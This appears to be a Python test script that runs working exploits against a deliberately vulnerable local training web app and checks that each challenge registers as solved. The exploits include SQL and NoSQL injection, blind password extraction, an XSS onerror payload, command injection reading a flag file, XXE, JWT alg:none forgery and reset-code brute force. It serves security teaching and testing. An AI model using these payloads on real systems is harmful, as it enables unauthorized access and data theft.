#!/usr/bin/env python3
"""End-to-end test of every hands-on challenge: perform the real exploit over
HTTP and assert the SERVER marks the challenge solved (never a UI-only flag).

Also verifies: student mode hides the solution, instructor mode reveals it,
progress tracking, hints, reset, and the instructor dashboard.
"""
import concurrent.futures
import json
import os
import re
import subprocess
import sys
import time
import urllib.error
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
BASE = "http://127.0.0.1:8097"
STUDENT = "tester@lab"
INSTR = "instructor-demo-key"
PASS, FAIL = [], []


def call(method, path, body=None, headers=None, raw=None, ctype=None):
    h = dict(headers or {})
    h.setdefault("X-Student", STUDENT)
    data = raw.encode() if raw is not None else (json.dumps(body).encode() if body is not None else None)
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    if raw is not None:
        req.add_header("Content-Type", ctype or "application/xml")
    elif body is not None:
        req.add_header("Content-Type", "application/json")
    try:
        r = urllib.request.urlopen(req, timeout=10)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def jget(path, **kw):
    s, b = call("GET", path, **kw)
    try:
        return s, json.loads(b)
    except Exception:
        return s, b


def check(cid, ok, detail=""):
    (PASS if ok else FAIL).append(cid)
    print(f"[{'PASS' if ok else 'FAIL'}] {cid} {detail}")


def solved(cid):
    s, d = jget("/api/challenges/" + cid)
    return d.get("status") == "solved"


def run():
    # ---- SQLi auth bypass ----
    s, b = call("POST", "/api/lab/sqli-auth-bypass/login", {"username": "administrator'--", "password": "x"})
    check("sqli-auth-bypass", s == 200 and "FLAG{" in b and solved("sqli-auth-bypass"), f"-> {s}")

    # ---- SQLi hidden records (UNION), then submit extracted flag ----
    payload = "' UNION SELECT username, secret_note FROM challenge_users WHERE username='carlos'-- "
    s, b = call("GET", "/api/lab/sqli-hidden-records/search?q=" + urllib.request.quote(payload))
    m = re.search(r"FLAG\{[^}]+\}", b)
    extracted = m.group(0) if m else ""
    s2, b2 = call("POST", "/api/challenges/sqli-hidden-records/submit", {"flag": extracted})
    check("sqli-hidden-records", bool(extracted) and json.loads(b2).get("correct") is True and solved("sqli-hidden-records"),
          f"extracted={extracted}")

    # ---- Blind SQLi: extract admin password char-by-char via the boolean oracle ----
    def exists(u):
        s, d = jget("/api/lab/sqli-blind/check?username=" + urllib.request.quote(u))
        return d.get("exists") is True
    charset = "abcdefghijklmnopqrstuvwxyz0123456789-!"
    pw = ""
    for pos in range(1, 40):
        # stop when no char matches at this position (password fully extracted)
        found = None
        for ch in charset:
            cond = f"administrator' AND SUBSTR(password,{pos},1)='{ch}"
            if exists(cond):
                found = ch; break
        if not found:
            break
        pw += found
    s3, b3 = call("POST", "/api/challenges/sqli-blind/submit", {"flag": pw})
    check("sqli-blind", pw == "blind-pw-9931" and json.loads(b3).get("correct") is True and solved("sqli-blind"),
          f"recovered pw={pw}")

    # ---- NoSQL auth bypass ----
    s, b = call("POST", "/api/lab/nosql-auth-bypass/login", {"username": "admin", "password": {"$ne": "x"}})
    check("nosql-auth-bypass", s == 200 and "FLAG{" in b and solved("nosql-auth-bypass"), f"-> {s}")

    # ---- Stored XSS: submit payload, admin-bot renders it, beacon fires ----
    s, b = call("POST", "/api/lab/stored-xss-support/ticket",
                {"subject": "hi", "message": "<img src=x onerror=\"fetch('/api/lab/stored-xss-support/beacon?id='+window.__tid)\">"})
    tid = json.loads(b)["ticket_id"]
    s2, b2 = call("POST", f"/api/lab/stored-xss-support/admin-bot/{tid}")
    check("stored-xss-support", json.loads(b2).get("xss_executed") is True and solved("stored-xss-support"), f"ticket={tid}")

    # ---- Reflected XSS: hitting the beacon (as the victim would) solves it ----
    s, b = call("GET", "/api/lab/reflected-xss-search/beacon?who=victim")
    check("reflected-xss-search", solved("reflected-xss-search"), f"-> {s}")

    # ---- DOM XSS ----
    s, b = call("GET", "/api/lab/dom-xss-fragment/beacon")
    check("dom-xss-fragment", solved("dom-xss-fragment"), f"-> {s}")

    # ---- OS command injection ----
    s, b = call("POST", "/api/lab/cmd-injection/ping", {"host": "127.0.0.1; cat /opt/lab/flag.txt"})
    m = re.search(r"FLAG\{[^}]+\}", b)
    s2, b2 = call("POST", "/api/challenges/cmd-injection/submit", {"flag": m.group(0) if m else ""})
    check("cmd-injection", bool(m) and json.loads(b2).get("correct") is True and solved("cmd-injection"), "")

    # ---- SSTI ----
    s, b = call("POST", "/api/lab/ssti-greeting/render", {"template": "{{ secret }}"})
    m = re.search(r"FLAG\{[^}]+\}", b)
    s2, b2 = call("POST", "/api/challenges/ssti-greeting/submit", {"flag": m.group(0) if m else ""})
    check("ssti-greeting", bool(m) and json.loads(b2).get("correct") is True and solved("ssti-greeting"), "")

    # ---- XXE ----
    xml = '<?xml version="1.0"?><!DOCTYPE p [<!ENTITY e SYSTEM "/opt/lab/xxe_flag.txt">]><invoice><note>&e;</note></invoice>'
    s, b = call("POST", "/api/lab/xxe-invoice/parse", raw=xml, ctype="application/xml")
    m = re.search(r"FLAG\{[^}]+\}", b)
    s2, b2 = call("POST", "/api/challenges/xxe-invoice/submit", {"flag": m.group(0) if m else ""})
    check("xxe-invoice", bool(m) and json.loads(b2).get("correct") is True and solved("xxe-invoice"), "")

    # ---- IDOR ----
    s, b = call("GET", "/api/lab/idor-statement/doc/1")
    m = re.search(r"FLAG\{[^}]+\}", b)
    s2, b2 = call("POST", "/api/challenges/idor-statement/submit", {"flag": m.group(0) if m else ""})
    check("idor-statement", bool(m) and json.loads(b2).get("correct") is True and solved("idor-statement"), "")

    # ---- JWT alg:none ----
    import base64
    def b64u(o): return base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()
    forged = b64u({"alg": "none"}) + "." + b64u({"sub": "student", "role": "admin"}) + "."
    s, b = call("GET", "/api/lab/jwt-none/admin", headers={"Authorization": "Bearer " + forged})
    check("jwt-none", s == 200 and "FLAG{" in b and solved("jwt-none"), f"-> {s}")

    # ---- enum + weak reset: brute the 4-digit code ----
    call("POST", "/api/lab/auth-enum-reset/forgot", {"username": "administrator"})
    done = False
    for code in range(0, 10000):
        s, b = call("POST", "/api/lab/auth-enum-reset/reset",
                    {"username": "administrator", "code": code, "new_password": "pwned"})
        if s == 200:
            done = True; break
    check("auth-enum-reset", done and solved("auth-enum-reset"), f"code found={done}")

    # ---- mass assignment ----
    call("PUT", "/api/lab/idor-mass-assign/profile", {"role": "admin"})
    s, b = call("GET", "/api/lab/idor-mass-assign/whoami")
    check("idor-mass-assign", "FLAG{" in b and solved("idor-mass-assign"), f"-> {s}")

    # ---- race coupon: parallel redemptions ----
    def redeem(_):
        return call("POST", "/api/lab/race-coupon/redeem", {"code": "ONCE50"})[0]
    with concurrent.futures.ThreadPoolExecutor(12) as ex:
        list(ex.map(redeem, range(12)))
    check("race-coupon", solved("race-coupon"), "")

    # ---- A02 misconfig debug endpoint (discover + flag) ----
    s, b = call("GET", "/api/lab/misconfig-debug/debug")
    m = re.search(r"FLAG\{[^}]+\}", b)
    s2, b2 = call("POST", "/api/challenges/misconfig-debug/submit", {"flag": m.group(0) if m else ""})
    check("misconfig-debug", bool(m) and json.loads(b2).get("correct") is True and solved("misconfig-debug"), "")

    # ---- A03 dependency confusion ----
    s, b = call("GET", "/api/lab/supply-depconfusion/resolve?name=vb-internal-utils")
    m = re.search(r"FLAG\{[^}]+\}", b)
    s2, b2 = call("POST", "/api/challenges/supply-depconfusion/submit", {"flag": m.group(0) if m else ""})
    check("supply-depconfusion", bool(m) and json.loads(b2).get("correct") is True and solved("supply-depconfusion"),
          "untrusted mirror won" if m else "no flag")

    # ---- A04 crack weak MD5 hash ----
    import hashlib as _hl
    s, b = call("GET", "/api/lab/crypto-md5/dump")
    admin_hash = next((u["md5"] for u in json.loads(b)["users"] if u["username"] == "admin"), "")
    cracked = next((w for w in ["sunshine", "password", "qwerty", "letmein"] if _hl.md5(w.encode()).hexdigest() == admin_hash), "")
    s2, b2 = call("POST", "/api/challenges/crypto-md5/submit", {"flag": cracked})
    check("crypto-md5", cracked == "sunshine" and json.loads(b2).get("correct") is True and solved("crypto-md5"),
          f"cracked={cracked}")

    # ---- A08 forge unverified webhook ----
    s, b = call("POST", "/api/lab/integrity-webhook/notify", {"event": "payment.succeeded", "account": "you", "amount": 5000})
    check("integrity-webhook", "FLAG{" in b and solved("integrity-webhook"), f"-> {s}")

    # ---- A09 silent escalation + log injection ----
    call("POST", "/api/lab/logging-bypass/promote")
    s, b = call("POST", "/api/lab/logging-bypass/log", {"event": "ok\n2099-01-01 actor=admin action=login detail=forged"})
    check("logging-bypass", "FLAG{" in b and solved("logging-bypass"), f"-> {s}")

    # ---- A10 fail-open auth (no auth header) ----
    s, b = call("GET", "/api/lab/exception-failopen/resource")
    check("exception-failopen", "FLAG{" in b and solved("exception-failopen"), f"-> {s}")

    # ---- mode separation ----
    s, d_student = jget("/api/challenges/sqli-auth-bypass")
    s, d_instr = jget("/api/challenges/sqli-auth-bypass?instructor_key=" + INSTR)
    check("mode-separation", ("solution" not in d_student) and ("solution" in d_instr) and ("flag" in d_instr),
          "student hides solution, instructor reveals")

    # ---- instructor dashboard ----
    s, d = jget("/api/instructor/overview?instructor_key=" + INSTR)
    s2, d2 = jget("/api/instructor/overview")  # no key -> 403
    check("instructor-dashboard", s == 200 and s2 == 403 and d["totals"]["students"] >= 1,
          f"students={d.get('totals',{}).get('students')}")

    # ---- reset ----
    call("POST", "/api/challenges/idor-statement/reset")
    check("reset", not solved("idor-statement"), "progress cleared")


def main():
    env = dict(os.environ, LAB_DATA_DIR=os.path.join(ROOT, "lab_data_chal"), BIND_HOST="127.0.0.1",
               PORT="8097", EMBED_INTERNAL_SERVICE="0", VULNBANK_DEBUG="1", INSTRUCTOR_KEY=INSTR)
    subprocess.run(["rm", "-rf", env["LAB_DATA_DIR"]])
    srv = subprocess.Popen(["python3", "run.py"], cwd=ROOT, env=env,
                            stdout=open(os.path.join(ROOT, "chal_test.log"), "w"), stderr=subprocess.STDOUT)
    try:
        for _ in range(40):
            try:
                urllib.request.urlopen(BASE + "/api/health", timeout=1); break
            except Exception:
                time.sleep(0.3)
        run()
    finally:
        srv.terminate()
        try:
            srv.wait(timeout=5)
        except subprocess.TimeoutExpired:
            srv.kill()
    print(f"\n{len(PASS)} OK, {len(FAIL)} failed")
    if FAIL:
        print("FAILED:", ", ".join(FAIL))
        sys.exit(1)


if __name__ == "__main__":
    main()
